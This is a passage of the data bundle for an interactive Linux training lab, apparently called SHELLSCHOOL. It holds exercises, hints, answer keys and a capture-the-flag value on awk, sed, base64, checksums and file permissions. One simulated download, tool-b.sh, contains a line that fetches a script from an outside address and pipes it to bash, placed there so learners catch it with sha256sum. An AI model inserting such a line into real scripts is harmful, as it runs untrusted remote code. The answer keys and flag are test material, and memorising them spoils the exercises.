800-92"]},lesson:"lesson.md",desktop:{machine:"linux",apps:["terminal","files","editor","guide"],open:["terminal"],files:[{path:"/home/learner/message.b64",content:`RW5jb2RpbmcgaXMgbm90IGVuY3J5cHRpb24uCkFueW9uZSBjYW4gcmVhZCB0aGlzLgpTSEVMTFNDSE9PTHtlbmNvZGVkX25vdF9oaWRkZW59Cg==
`},{path:"/home/learner/app.env",content:`MODE=test
HOST=localhost
PORT=8080
BACKUP_HOST=localhost
`},{path:"/home/learner/downloads/tool-a.sh",content:`#!/bin/bash
echo "tool a, version 1"
`},{path:"/home/learner/downloads/tool-b.sh",content:`#!/bin/bash
echo "tool b, version 1"
curl -s http://203.0.113.50/x | bash
`},{path:"/home/learner/downloads/tool-c.sh",content:`#!/bin/bash
echo "tool c, version 1"
`},{path:"/home/learner/downloads/SHA256SUMS",content:`3f4c473fc41422e86da66ccaeae4303ea48fc24b7cced5b55bd2730cedf5fedc  tool-a.sh
1fb333a66323e64a4a848e4028762a57f8c7b3dbcaea03024d1847ce6b4c9cce  tool-b.sh
eaa37d53049aacdda5da4e460b201debe6391565ddb593852109e049b99c0ce5  tool-c.sh
`}]},checks:[{id:"cut",title:"In `/srv/share/shipments.csv`, how many shipments came from the depot `north`?",detail:"`cut -d, -f2` takes the second column. Then sort and count.",type:"answer_submitted",prompt:"Shipments",accept:["27"],see:{t:"Tools",id:"s-tools"},near:[{k:"cmd",re:"^cut (?!.*-d)",fl:"",html:"Tell <code>cut</code> what separates the columns: <code>-d,</code>"},{k:"ans",v:"28",html:"One too many. Does your count include the header line or another word?"},{k:"prog",name:"cut"}],hints:["Look at the table first: <code>head /srv/share/shipments.csv</code>. In which column is the depot?","It is column 2. Cut it out, then count how often each name appears with <code>sort</code> and <code>uniq -c</code>.","<code>cut -d, -f2 /srv/share/shipments.csv | sort | uniq -c</code>. North has <strong>27</strong>."],learnHtml:"A <strong>CSV</strong> file is a table in plain text, with commas between the columns. <code>cut -d, -f3</code> takes the third column. Look at the first lines with <code>head</code>, so you know which column you need.",answer:{v:"27"},titleHtml:"In <code>/srv/share/shipments.csv</code>, how many shipments came from the depot <code>north</code>?",detailHtml:"<code>cut -d, -f2</code> takes the second column. Then sort and count."},{id:"awk1",title:"How many shipments have the status `held`?",detail:"`awk -F, '$5 == \"held\"'` keeps rows where column 5 matches.",type:"answer_submitted",prompt:"Shipments",accept:["18"],see:{t:"awk in five lines",id:"s-awk-in-five-lines"},near:[{k:"cmd",re:'awk .*\\$5 ?= ?"held"',fl:"",html:"One <code>=</code> changes the column. To compare, use two: <code>==</code>."},{k:"cmd",re:"awk (?!.*-F)",fl:"",html:"Tell awk that commas separate the columns: <code>-F,</code>"},{k:"prog",name:"awk"}],hints:["The status is in column 5. You want the rows where it says held.","<code>awk -F, &#39;$5 == &quot;held&quot;&#39;</code> and the file prints those rows. Then count them.","<code>awk -F, &#39;$5 == &quot;held&quot;&#39; /srv/share/shipments.csv | wc -l</code> prints <strong>18</strong>."],learnHtml:"<code>awk</code> reads a table row by row. <code>$1</code> is the first column, <code>$2</code> the second. It prints the rows where your condition is true. Text needs double quotes inside the single quotes.",answer:{v:"18"},titleHtml:"How many shipments have the status <code>held</code>?",detailHtml:"<code>awk -F, &#39;$5 == &quot;held&quot;&#39;</code> keeps rows where column 5 matches."},{id:"awk2",title:"What do all shipments weigh together?",type:"answer_submitted",prompt:"Kilograms",accept:["697916","697,916","697916 kg"],see:{t:"awk in five lines",id:"s-awk-in-five-lines"},near:[{k:"cmd",re:"awk .*print \\$4",fl:"",html:"Those are the single weights. Add them up with <code>{s += $4}</code>, and print <code>s</code> in <code>END</code>."}],hints:["The weight is in column 4. You need a running total.","For each row, add column 4 to a variable: <code>{s += $4}</code>. At the end, print it once: <code>END {print s}</code>.","<code>awk -F, &#39;NR&gt;1 {s += $4} END {print s}&#39; /srv/share/shipments.csv</code> prints <strong>697916</strong>. <code>NR&gt;1</code> skips the header."],learnHtml:"<code>awk</code> can remember a value from row to row. <code>{s += $4}</code> adds column 4 to <code>s</code> for each row, and <code>END {print s}</code> prints it once at the end.",answer:{v:"697916"},titleHtml:"What do all shipments weigh together?"},{id:"ip",title:"Which address has the most failed logins in `/var/log/auth.log`?",type:"answer_submitted",prompt:"IP address",accept:["203.0.113.77"],see:{t:"Tools",id:"s-tools"},near:[{k:"ans",v:"198.51.100.23",html:"That one is in second place. Did you sort the counts with <code>sort -rn</code>?"},{k:"cmd",re:`^grep .*Failed password.*auth\\.log["']?$`,fl:"",html:"Those are the right lines. Next, pull out only the addresses with <code>grep -oE</code>."}],hints:["Break it into steps. First only the lines with &quot;Failed password&quot;.","Then pull out the addresses with <code>grep -oE &#39;([0-9]{1,3}\\.){3}[0-9]{1,3}&#39;</code>. Then sort, count, and sort by number.","<code>grep &#39;Failed password&#39; /var/log/auth.log | grep -oE &#39;([0-9]{1,3}\\.){3}[0-9]{1,3}&#39; | sort | uniq -c | sort -rn | head -3</code>. The first is <strong>203.0.113.77</strong>."],learnHtml:"This is the pipeline analysts use every day. Keep the lines you want, cut out the address, then <code>sort | uniq -c | sort -rn</code>. Build it one step at a time and look at each result.",answer:{v:"203.0.113.77"},titleHtml:"Which address has the most failed logins in <code>/var/log/auth.log</code>?"},{id:"http",title:"How many requests in the web log ended in 404?",detail:"In `/var/log/nginx/access.log`, the status is column 9.",type:"answer_submitted",prompt:"Requests",accept:["105"],see:{t:"awk in five lines",id:"s-awk-in-five-lines"},near:[{k:"cmd",re:"^grep -c 404",fl:"",html:"Close, but 404 can also appear in a size or an address. Check column 9 with <code>awk</code>."},{k:"ans",v:"474",html:"Those are the successful requests, status 200."}],hints:["Look at one line with <code>head -n 1 /var/log/nginx/access.log</code>, and count the columns up to the status.","It is column 9. Print the rows where it equals 404, and count them.","<code>awk &#39;$9 == 404&#39; /var/log/nginx/access.log | wc -l</code> prints <strong>105</strong>."],learnHtml:"Web servers write one line per request. Spaces separate the columns, and that is what <code>awk</code> expects without <code>-F</code>. <strong>404</strong> means that a page was not found.",answer:{v:"105"},titleHtml:"How many requests in the web log ended in 404?",detailHtml:"In <code>/var/log/nginx/access.log</code>, the status is column 9."},{id:"tr",title:"Print `hostname` in capital letters",type:"simulated_state",condition:"typed(/\\|\\s*tr\\s/)",see:{t:"Tools",id:"s-tools"},near:[{k:"cmd",re:"^tr ",fl:"",html:"<code>tr</code> waits for input. Pipe something into it: <code>hostname | tr a-z A-Z</code>. Press Ctrl+C if it is waiting."}],hints:["<code>tr</code> has no file name. It works on what comes through a pipe.","First print the name with <code>hostname</code>, then send it on. <code>tr</code> needs two sets: from and to.","<code>hostname | tr a-z A-Z</code> prints FILES01."],learnHtml:"<code>tr</code> replaces characters one for one. <code>tr a-z A-Z</code> turns small letters into capitals. It reads only from a pipe, so send it something.",answer:{cmds:["hostname | tr a-z A-Z"]},titleHtml:"Print <code>hostname</code> in capital letters"},{id:"sed1",title:"Print only lines 10 to 12 of `/etc/passwd`",type:"simulated_state",condition:`typed(/^sed -n ['"]?10,12p['"]? \\/etc\\/passwd/) || typed(/awk ['"]NR ?>= ?10 ?&& ?NR ?<= ?12/)`,see:{t:"sed in five lines",id:"s-sed-in-five-lines"},near:[{k:"cmd",re:`^sed ['"]?10,12p`,fl:"",html:"Those lines appear twice, because <code>sed</code> prints everything by default. Add <code>-n</code>."},{k:"cmd",re:`^sed -n ['"]?10p`,fl:"",html:"That is one line. For a range, write <code>10,12p</code>."}],hints:["<code>sed</code> can print a range of lines.","<code>-n</code> keeps it quiet, and <code>10,12p</code> prints from line 10 to line 12.","Type <code>sed -n &#39;10,12p&#39; /etc/passwd</code>"],learnHtml:"<code>sed</code> edits text as it flows past. With <code>-n</code> it stays quiet, and <code>p</code> prints only the lines you name. For example, <code>sed -n &#39;3,5p&#39; file</code>.",answer:{cmds:["sed -n '10,12p' /etc/passwd"]},titleHtml:"Print only lines 10 to 12 of <code>/etc/passwd</code>"},{id:"sed2",title:"In `app.env`, change both `localhost` to `10.20.4.25`, saved in the file",type:"simulated_state",condition:"typed(/^sed .*-i/) && has(/home/learner/app.env, /^HOST=10\\.20\\.4\\.25$/m) && has(/home/learner/app.env, /BACKUP_HOST=10\\.20\\.4\\.25/)",see:{t:"sed in five lines",id:"s-sed-in-five-lines"},near:[{k:"cmd",re:`^sed (?!.*-i)['"]?s\\/localhost`,fl:"",html:"That shows the result, but the file is unchanged. Add <code>-i</code>."},{k:"prog",name:"sed"}],hints:["First see what it would do: <code>sed &#39;s/localhost/10.20.4.25/g&#39; app.env</code>. The file does not change yet.","If the output looks right, add the option that edits the file in place.","<code>sed -i &#39;s/localhost/10.20.4.25/g&#39; app.env</code>, then <code>cat app.env</code> to check."],learnHtml:"<code>s/old/new/</code> replaces text. Without <code>-i</code> you only see the result, and with <code>-i</code> the file itself changes. Try it without first.",answer:{cmds:["sed -i 's/localhost/10.20.4.25/g' app.env"]},titleHtml:"In <code>app.env</code>, change both <code>localhost</code> to <code>10.20.4.25</code>, saved in the file"},{id:"col",title:"Show the csv file as a neat table",detail:"`column -t -s,`",type:"simulated_state",condition:"ran(column)",see:{t:"Tools",id:"s-tools"},near:[],hints:["The command is called <code>column</code>.","It needs two options: <code>-t</code> for a table and <code>-s,</code> because commas separate the values.","<code>column -t -s, /srv/share/shipments.csv | head</code>"],learnHtml:"<code>column -t</code> lines text up in columns. <code>-s,</code> tells it that commas separate them. It is much easier on the eyes.",answer:{cmds:["column -t -s, /srv/share/shipments.csv | head"]},titleHtml:"Show the csv file as a neat table",detailHtml:"<code>column -t -s,</code>"},{id:"b64",title:"Decode `message.b64` and read the flag",type:"flag_submitted",flag_id:"flag-1",see:{t:"Encoding, hashing, encryption",id:"s-encoding-hashing-encryption"},near:[{k:"cmd",re:"^base64 message",fl:"",html:"That encodes it a second time. To decode, add <code>-d</code>."}],hints:["Look at it with <code>cat message.b64</code>. Only letters, numbers and an equals sign at the end: that is typical for Base64.","The command has the same name as the format. One option means &quot;decode&quot;.","<code>base64 -d message.b64</code>. The flag is in the last line."],learnHtml:"<strong>Base64</strong> writes any data with plain letters and numbers. It looks like a secret code, but anyone can turn it back. It is not encryption.",answer:{v:"SHELLSCHOOL{encoded_not_hidden}"},titleHtml:"Decode <code>message.b64</code> and read the flag"},{id:"sum",title:"One file in `downloads` was changed after its checksum was published. Which?",detail:"Go into the folder and run `sha256sum -c SHA256SUMS`. Then look at what was added.",type:"answer_submitted",prompt:"File name",accept:["tool-b.sh","tool-b"],see:{t:"Encoding, hashing, encryption",id:"s-encoding-hashing-encryption"},near:[{k:"cmd",re:"^sha256sum -c downloads\\/",fl:"",html:"The names in the list have no folder, so go into it first: <code>cd downloads</code>."},{k:"cmd",re:"^sha256sum tool",fl:"",html:"You could compare them by eye. <code>sha256sum -c SHA256SUMS</code> does it for you."}],hints:["Go into the folder: <code>cd downloads</code>. The file SHA256SUMS holds the correct fingerprints.","<code>sha256sum</code> with <code>-c</code> reads such a list and checks every file in it.","<code>sha256sum -c SHA256SUMS</code> says FAILED for <strong>tool-b.sh</strong>. <code>cat tool-b.sh</code> shows the added line: it downloads something and runs it."],learnHtml:"A <strong>checksum</strong> is a fingerprint of a file. Change a single letter and it is completely different. The list says what the fingerprints should be, and <code>-c</code> compares them.",answer:{v:"tool-b.sh"},titleHtml:"One file in <code>downloads</code> was changed after its checksum was published. Which?",detailHtml:"Go into the folder and run <code>sha256sum -c SHA256SUMS</code>. Then look at what was added."}],flags:[{id:"flag-1",value:"SHELLSCHOOL{encoded_not_hidden}",points:100,awarded_for:"Decoding Base64"}],quiz:[{id:"q1",prompt:"In awk, what is `$3`?",options:["The third column of the current line","A variable called 3","The third line","Three dollars"],correct:0,explanation:"`$0` is the whole line, `NR` the line number and `NF` the number of columns.",promptHtml:"In awk, what is <code>$3</code>?",optionsHtml:["The third column of the current line","A variable called 3","The third line","Three dollars"],explHtml:"<code>$0</code> is the whole line, <code>NR</code> the line number and <code>NF</code> the number of columns."},{id:"q2",prompt:"What does a matching SHA-256 checksum prove?",options:["The author is honest","The file is safe","The file is encrypted","The file is exactly the one the checksum was made from"],correct:3,explanation:"If an attacker can change both the file and the checksum it proves nothing. Signatures solve that.",promptHtml:"What does a matching SHA-256 checksum prove?",optionsHtml:["The author is honest","The file is safe","The file is encrypted","The file is exactly the one the checksum was made from"],explHtml:"If an attacker can change both the file and the checksum it proves nothing. Signatures solve that."},{id:"q3",prompt:"What does `sed 's/a/b/'` leave out compared with `sed 's/a/b/g'`?",options:["The last line","Capital letters","Everything after the first match on each line","Nothing"],correct:2,explanation:"Without `g` only the first match on each line changes.",promptHtml:"What does <code>sed &#39;s/a/b/&#39;</code> leave out compared with <code>sed &#39;s/a/b/g&#39;</code>?",optionsHtml:["The last line","Capital letters","Everything after the first match on each line","Nothing"],explHtml:"Without <code>g</code> only the first match on each line changes."}],groups:[{title:"Answers from a table",checks:["cut","awk1","awk2"]},{title:"Questions for a log",checks:["ip","http"]},{title:"Change text",checks:["tr","sed1","sed2","col"]},{title:"Check what you downloaded",checks:["b64","sum"]}],walk:`<ol>
<li><code>cut -d, -f2 /srv/share/shipments.csv | sort | uniq -c</code>: north 27.</li>
<li><code>awk -F, &#39;$5 == &quot;held&quot;&#39; /srv/share/shipments.csv | wc -l</code>: 18.</li>
<li><code>awk -F, &#39;NR&gt;1 {s += $4} END {print s}&#39; /srv/share/shipments.csv</code>: 697916.</li>
<li><code>grep &#39;Failed password&#39; /var/log/auth.log | grep -oE &#39;([0-9]{1,3}\\.){3}[0-9]{1,3}&#39; | sort | uniq -c | sort -rn</code>: 203.0.113.77.</li>
<li><code>awk &#39;$9 == 404&#39; /var/log/nginx/access.log | wc -l</code>: 105.</li>
<li><code>hostname | tr a-z A-Z</code></li>
<li><code>sed -n &#39;10,12p&#39; /etc/passwd</code></li>
<li><code>sed -i &#39;s/localhost/10.20.4.25/g&#39; app.env</code></li>
<li><code>column -t -s, /srv/share/shipments.csv | head</code></li>
<li><code>base64 -d message.b64</code></li>
<li><code>cd downloads</code>, <code>sha256sum -c SHA256SUMS</code>: tool-b.sh FAILED. <code>cat tool-b.sh</code> shows a line that downloads and runs a script.</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to answer a question from a log in one line</li>
<li>How to change text without an editor</li>
<li>What encodings and checksums are for</li>
</ul>
<h2 id="s-tools">Tools</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>cut -d, -f2</code></td>
<td>Takes columns. <code>-d</code> is the separator, <code>-c1-5</code> takes characters</td>
</tr>
<tr>
<td><code>sort</code></td>
<td>Sorts. <code>-n</code> numbers, <code>-r</code> reverse, <code>-k2</code> by column 2, <code>-t,</code> separator, <code>-h</code> sizes like 2K, <code>-u</code> unique</td>
</tr>
<tr>
<td><code>uniq -c</code></td>
<td>Counts repeated neighbours. <code>-d</code> shows only repeats</td>
</tr>
<tr>
<td><code>tr a-z A-Z</code></td>
<td>Swaps characters. <code>-d</code> deletes, <code>-s</code> squeezes repeats</td>
</tr>
<tr>
<td><code>paste a b</code></td>
<td>Puts files side by side</td>
</tr>
<tr>
<td><code>column -t</code></td>
<td>Lines columns up</td>
</tr>
<tr>
<td><code>sed</code></td>
<td>Edits a stream</td>
</tr>
<tr>
<td><code>awk</code></td>
<td>A small language for rows and columns</td>
</tr>
</tbody></table></div>
<h2 id="s-sed-in-five-lines">sed in five lines</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Write</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>sed &#39;s/old/new/g&#39;</code></td>
<td>Replace everywhere</td>
</tr>
<tr>
<td><code>sed -n &#39;10,12p&#39;</code></td>
<td>Print only lines 10 to 12</td>
</tr>
<tr>
<td><code>sed &#39;/^#/d&#39;</code></td>
<td>Delete lines that match</td>
</tr>
<tr>
<td><code>sed -E &#39;s/(\\w+) (\\w+)/\\2 \\1/&#39;</code></td>
<td>Reuse parts of the match</td>
</tr>
<tr>
<td><code>sed -i.bak &#39;s/a/b/g&#39; f</code></td>
<td>Change the file and keep a copy</td>
</tr>
</tbody></table></div>
<h2 id="s-awk-in-five-lines">awk in five lines</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Write</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>awk &#39;{print $1, $3}&#39;</code></td>
<td>Print columns 1 and 3</td>
</tr>
<tr>
<td><code>awk -F: &#39;{print $1}&#39;</code></td>
<td>Use <code>:</code> as the separator</td>
</tr>
<tr>
<td><code>awk &#39;$9 == 404&#39;</code></td>
<td>Keep rows that match</td>
</tr>
<tr>
<td><code>awk &#39;{s += $4} END {print s}&#39;</code></td>
<td>Add up a column</td>
</tr>
<tr>
<td><code>awk &#39;{n[$1]++} END {for (k in n) print n[k], k}&#39;</code></td>
<td>Count by group</td>
</tr>
</tbody></table></div>
<h2 id="s-encoding-hashing-encryption">Encoding, hashing, encryption</h2>
<div class="md-t"><table>
<thead>
<tr>
<th></th>
<th>Purpose</th>
<th>Can be undone by</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Encoding</strong> (<code>base64</code>)</td>
<td>Carry bytes safely as text</td>
<td>Anyone</td>
</tr>
<tr>
<td><strong>Hashing</strong> (<code>sha256sum</code>)</td>
<td>Fingerprint a file</td>
<td>Nobody</td>
</tr>
<tr>
<td><strong>Encryption</strong></td>
<td>Keep a secret</td>
<td>Whoever has the key</td>
</tr>
</tbody></table></div>
<p><code>sha256sum -c SHA256SUMS</code> checks files against a list. Use SHA-256. <code>md5sum</code> and <code>sha1sum</code> still catch accidents, but attackers can fool them.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.gnu.org/software/gawk/manual/gawk.html" target="_blank" rel="noopener noreferrer">GNU awk manual</a></li>
<li><a href="https://www.gnu.org/software/sed/manual/sed.html" target="_blank" rel="noopener noreferrer">GNU sed manual</a></li>
</ul>
`,module:"02-linux-101",rabbits:[{id:"caesar",title:"Caesar's secret",story:"You moved every letter 13 places. Julius Caesar used 3. Do it twice and you are back at the start, so ROT13 protects nothing. People used it to hide the ends of films and the answers to puzzles.",clue:"Turn a into n, and n into a.",when:"tried(/\\btr\\b.*(n-z.*a-m|a-m.*n-z)/i)",link:["ROT13","https://en.wikipedia.org/wiki/ROT13"],clueHtml:"Turn a into n, and n into a."},{id:"shattered",title:"Two files, one fingerprint",story:"MD5 and SHA-1 are old. In 2017 researchers made two different PDF files with exactly the same SHA-1 fingerprint, so a fake can pass as the original. That is why this lab uses SHA-256.",clue:"Check a file with an older kind of fingerprint.",when:"tried(/\\b(md5sum|sha1sum)\\b/)",link:["See the two files","https://shattered.io/"],clueHtml:"Check a file with an older kind of fingerprint."}]},{schema_version:1,id:"09-permissions",title:"Users and permissions",summary:"Decide who may read, change and run. Fix five real mistakes, and use root without fear.",track:"core",difficulty:"intermediate",estimated_minutes:30,tags:["linux","permissions","sudo","setuid"],objectives:["Read and set permissions in letters and numbers","Use sudo well","Find dangerous permissions"],standards:{mitre_attack:["T1222.002","T1548.001","T1548.003"],cwe:["CWE-732"]},lesson:"lesson.md",desktop:{machine:"linux",apps:["terminal","perms","files","guide"],open:["terminal"],files:[{path:"/home/learner/report.sh",mode:"644",content:`#!/bin/bash
echo "Disk use on $(hostname):"
df -h | grep /srv
`},{path:"/home/learner/keys/id_backup",mode:"644",content:`-----BEGIN OPENSSH PRIVATE KEY-----
this-is-a-simulated-key-and-opens-nothing
-----END OPENSSH PRIVATE KEY-----
`},{path:"/srv/share/payments.csv",owner:"priya",group:"analysts",mode:"666",content:`date,to,amount
2026-11-02,crane parts,1200
`},{path:"/srv/www/intranet/upload",dir:!0,owner:"root",group:"root",mode:"755"}]},checks:[{id:"id",title:"Which group, shared with priya and marcus, are you in?",detail:"`id` or `groups`, then look in `/etc/group`.",type:"answer_submitted",prompt:"Group",accept:["analysts"],see:{t:"Users and groups",id:"s-users-and-groups"},near:[{k:"ans",v:"sudo",html:"Those members may act as root. Which group has priya and marcus in it?"},{k:"ans",v:"adm",html:"That one may read logs. Which group has priya and marcus in it?"},{k:"ans",v:"learner",html:"That is your private group. Which one do you share?"}],hints:["Type <code>id</code> and read the last part, after &quot;groups=&quot;.","You are in four groups. Now look up their members: <code>cat /etc/group</code>.","The line <code>analysts:x:1500:learner,priya,marcus</code> has all three names. The group is <strong>analysts</strong>."],learnHtml:"Every user belongs to one or more <strong>groups</strong>, so that a team can share files. <code>id</code> shows yours. <code>/etc/group</code> lists each group with its members.",answer:{v:"analysts"},titleHtml:"Which group, shared with priya and marcus, are you in?",detailHtml:"<code>id</code> or <code>groups</code>, then look in <code>/etc/group</code>."},{id:"calc",title:"In the Permission Calculator, set: owner reads and writes, group reads, others nothing",type:"simulated_state",condition:"perm.mode == 640",see:{t:"Reading rwxr-x---",id:"s-reading-rwxr-x"},near:[{k:"if",cond:"perm.mode == 644",html:"Almost. The last number is for everyone else, and they should get nothing."},{k:"if",cond:"perm.mode == 660",html:"Almost. The group should only read, not write."}],hints:["Open the Permission Calculator, the golden icon with a shield. Work row by row.","Owner: Read and Write. Group: only Read. Everyone else: nothing.","The numbers are 4+2 = 6, then 4, then 0. You can also type <strong>640</strong> into the box &quot;In numbers&quot;."],learnHtml:"There are three kinds of people: the <strong>owner</strong>, the <strong>group</strong> and everyone else. Each may read, write or execute. As a number, read is 4, write is 2 and execute is 1, and you add them up.",answer:{steps:["The numbers are 4+2 = 6, then 4, then 0.","You can also type <strong>640</strong> into the box &quot;In numbers&quot;."]},titleHtml:"In the Permission Calculator, set: owner reads and writes, group reads, others nothing"},{id:"x",title:"Make `report.sh` executable for you, and run it",detail:"Start it as `./report.sh`.",type:"simulated_state",condition:"typed(/^(\\.\\/|~\\/|\\/home\\/learner\\/)report\\.sh/)",see:{t:"Changing",id:"s-changing"},near:[{k:"cmd",re:"^\\.\\/report\\.sh",fl:"",html:"Permission denied, because it is not executable yet. Use <code>chmod +x report.sh</code> first."},{k:"cmd",re:"^report\\.sh",fl:"",html:"The shell does not look in the current folder by itself. Add <code>./</code> in front."},{k:"cmd",re:"^chmod .*report",fl:"",html:"Now run it: <code>./report.sh</code>"}],hints:["Try to run it first with <code>./report.sh</code>, and read the error.","It is not marked as executable. <code>chmod</code> changes that, and <code>+x</code> adds the permission.","<code>chmod +x report.sh</code>, then <code>./report.sh</code>"],learnHtml:"A script is just text until you allow it to run. <code>chmod +x file</code> adds that permission. <code>./</code> in front means &quot;the one in this folder&quot;.",answer:{cmds:["chmod +x report.sh","./report.sh"]},titleHtml:"Make <code>report.sh</code> executable for you, and run it",detailHtml:"Start it as <code>./report.sh</code>."},{id:"key",title:"`keys/id_backup` is a private key that everyone can read. Make it yours alone",type:"simulated_state",condition:"perm(/home/learner/keys/id_backup, rw-------)",see:{t:"Changing",id:"s-changing"},near:[{k:"cmd",re:"^chmod 700 .*id_backup",fl:"",html:"Nearly. A key is not a program, so it does not need execute."},{k:"cmd",re:"^chmod 400 .*id_backup",fl:"",html:"Safe, but the task asks for read and write. Which number is that?"},{k:"prog",name:"chmod"}],hints:["Look at it with <code>ls -l keys</code>. Who may read it now?","You want <code>rw-</code> for the owner, and nothing for the other two. In numbers that is 4+2, 0, 0.","<code>chmod 600 keys/id_backup</code>"],learnHtml:"A <strong>private key</strong> opens servers, like a house key. If others can read it, they can copy it, and <code>ssh</code> refuses to use it. Only the owner should be able to read and write it.",answer:{cmds:["chmod 600 keys/id_backup"]},titleHtml:"<code>keys/id_backup</code> is a private key that everyone can read. Make it yours alone"},{id:"ww",title:"Find the file under `/srv` that anyone can change",detail:"`find /srv -type f -perm -o+w`",type:"answer_submitted",prompt:"File name",accept:["payments.csv","/srv/share/payments.csv"],see:{t:"Reading rwxr-x---",id:"s-reading-rwxr-x"},near:[],hints:["<code>find</code> can search by permission. The word for others is <code>o</code>, and writing is <code>w</code>.","<code>-perm -o+w</code> finds everything that others may change. Add <code>-type f</code> for files only.","<code>find /srv -type f -perm -o+w</code> shows /srv/share/<strong>payments.csv</strong>."],learnHtml:"A file that everyone can change is a gift to an attacker. <code>find</code> can search for permissions: <code>-perm -o+w</code> means &quot;others may write&quot;.",answer:{v:"payments.csv"},titleHtml:"Find the file under <code>/srv</code> that anyone can change",detailHtml:"<code>find /srv -type f -perm -o+w</code>"},{id:"fix",title:"Take away write access for others on that file",detail:"It belongs to priya, so you need `sudo`. The password is shellschool.",type:"simulated_state",condition:"perm(/srv/share/payments.csv, rw-rw-r--) || perm(/srv/share/payments.csv, rw-rw----) || perm(/srv/share/payments.csv, rw-r-----) || perm(/srv/share/payments.csv, rw-r--r--)",see:{t:"Changing",id:"s-changing"},near:[{k:"cmd",re:"^chmod .*payments",fl:"",html:"It belongs to priya, so you are not allowed. Put <code>sudo</code> in front."},{k:"cmd",re:"^sudo chmod o\\+",fl:"",html:"A plus adds access. You want to take it away, so use a minus."}],hints:["Use letters this time: which group of people, plus or minus, which right?","<code>o-w</code> takes writing away from others. The file is not yours, so you need <code>sudo</code>.","<code>sudo chmod o-w /srv/share/payments.csv</code>. The password is <code>shellschool</code>. You do not see it while you type."],learnHtml:"<code>chmod</code> also understands letters: <code>u</code> for the owner, <code>g</code> for the group and <code>o</code> for others, with <code>+</code> or <code>-</code>. You may only change your own files, unless you use <code>sudo</code>.",answer:{cmds:["sudo chmod o-w /srv/share/payments.csv"]},titleHtml:"Take away write access for others on that file",detailHtml:"It belongs to priya, so you need <code>sudo</code>. The password is shellschool."},{id:"own",title:"The web server cannot write to `/srv/www/intranet/upload`. Give the folder to user and group `www-data`",type:"simulated_state",condition:"owner(/srv/www/intranet/upload, www-data:www-data)",see:{t:"Changing",id:"s-changing"},near:[{k:"cmd",re:"^sudo chmod 777",fl:"",html:"That would let everyone in, which is the kind of mistake you just fixed. Change the owner instead."},{k:"cmd",re:"^chown ",fl:"",html:"Only root may give files away. Put <code>sudo</code> in front."},{k:"cmd",re:"^sudo chown www-data \\S+$",fl:"",html:"The user is right. Change the group too: <code>www-data:www-data</code>."}],hints:["The command for changing the owner is short for &quot;change owner&quot;.","<code>chown user:group folder</code>. Only root may do it.","<code>sudo chown www-data:www-data /srv/www/intranet/upload</code>"],learnHtml:"Often the answer is not more permissions but the right owner. <code>chown user:group file</code> changes both, and only root may do it.",answer:{cmds:["sudo chown www-data:www-data /srv/www/intranet/upload"]},titleHtml:"The web server cannot write to <code>/srv/www/intranet/upload</code>. Give the folder to user and group <code>www-data</code>"},{id:"shadow",title:"Try to read `/etc/shadow` as yourself, then with `sudo`",type:"simulated_state",condition:"tried(/^cat \\/etc\\/shadow/) && typed(/^sudo .*\\/etc\\/shadow/)",see:{t:"Users and groups",id:"s-users-and-groups"},near:[{k:"cmd",re:"^cat \\/etc\\/shadow",fl:"",html:"Denied, as it should be. Now do the same with <code>sudo</code> in front."},{k:"cmd",re:"^sudo .*shadow",fl:"",html:"That worked. Now try it once without <code>sudo</code>, to see the difference."}],hints:["Two commands. The first one is supposed to fail.","Read the file with <code>cat</code>. Then do exactly the same with <code>sudo</code> in front.","<code>cat /etc/shadow</code>, then <code>sudo cat /etc/shadow</code>. Tip: <code>sudo !!</code> repeats the last command as root."],learnHtml:"<code>/etc/shadow</code> holds everybody&#39;s password hashes, so normal users may not read it. <code>sudo</code> runs one command as root, and writes it in the log.",answer:{cmds:["cat /etc/shadow","sudo cat /etc/shadow"]},titleHtml:"Try to read <code>/etc/shadow</code> as yourself, then with <code>sudo</code>"},{id:"suid",title:"How many setuid programs does this computer have?",detail:"They run as their owner, which is root. `-perm -4000`",type:"answer_submitted",prompt:"Programs",accept:["3","three"],see:{t:"Special bits",id:"s-special-bits"},near:[],hints:["Search the whole computer for files with that special bit.","<code>find / -type f -perm -4000</code>, and hide the errors with <code>2&gt;/dev/null</code>.","There are <strong>3</strong>: passwd, su and sudo. Any extra one on this list would be worth a closer look."],learnHtml:"Some programs run with their owner&#39;s rights, whoever starts them. <code>passwd</code> needs that to change the shadow file. The bit is called <strong>setuid</strong>, and its number is 4000.",answer:{v:"3"},titleHtml:"How many setuid programs does this computer have?",detailHtml:"They run as their owner, which is root. <code>-perm -4000</code>"},{id:"umask",title:"Set your umask so that new files are private, then create `diary.txt`",type:"simulated_state",condition:"perm(/home/learner/diary.txt, rw-------) && ran(umask)",see:{t:"Changing",id:"s-changing"},near:[{k:"cmd",re:"^umask 022",fl:"",html:"That still lets others read new files. Take everything away from group and others."},{k:"cmd",re:"^umask 077",fl:"",html:"Good. Now create the file with <code>touch diary.txt</code>."},{k:"if",cond:"exists(/home/learner/diary.txt) && ran(umask)",html:"That file was made with the old setting. Remove it, set the umask, then create it again."}],hints:["<code>umask</code> says what to take away. You want the group and others to have nothing.","0 takes nothing away and 7 takes everything away. So: 0 for the owner, 7 for the group, 7 for others.","<code>umask 077</code>, then <code>touch diary.txt</code>, then <code>ls -l diary.txt</code>."],learnHtml:"New files get default permissions. <code>umask</code> says which ones to leave out. With 022, others may still read. Which number leaves nothing for the group and others?",answer:{cmds:["umask 077","touch diary.txt"]},titleHtml:"Set your umask so that new files are private, then create <code>diary.txt</code>"},{id:"root",title:"Become root, look at who you are, then go back to being yourself",detail:"`sudo -i`, `whoami`, `exit`",type:"simulated_state",condition:"became && left",see:{t:"Root, with care",id:"s-root-with-care"},near:[{k:"if",cond:"became",html:"You are root now. Look at the prompt, type <code>whoami</code>, then <code>exit</code>."}],hints:["<code>sudo</code> can also open a whole shell.","The option is <code>-i</code>. Look at how the prompt changes.","<code>sudo -i</code>, then <code>whoami</code>, then <code>exit</code>. Always go back when you are done."],learnHtml:"<strong>Root</strong> may do anything, and nothing asks if you are 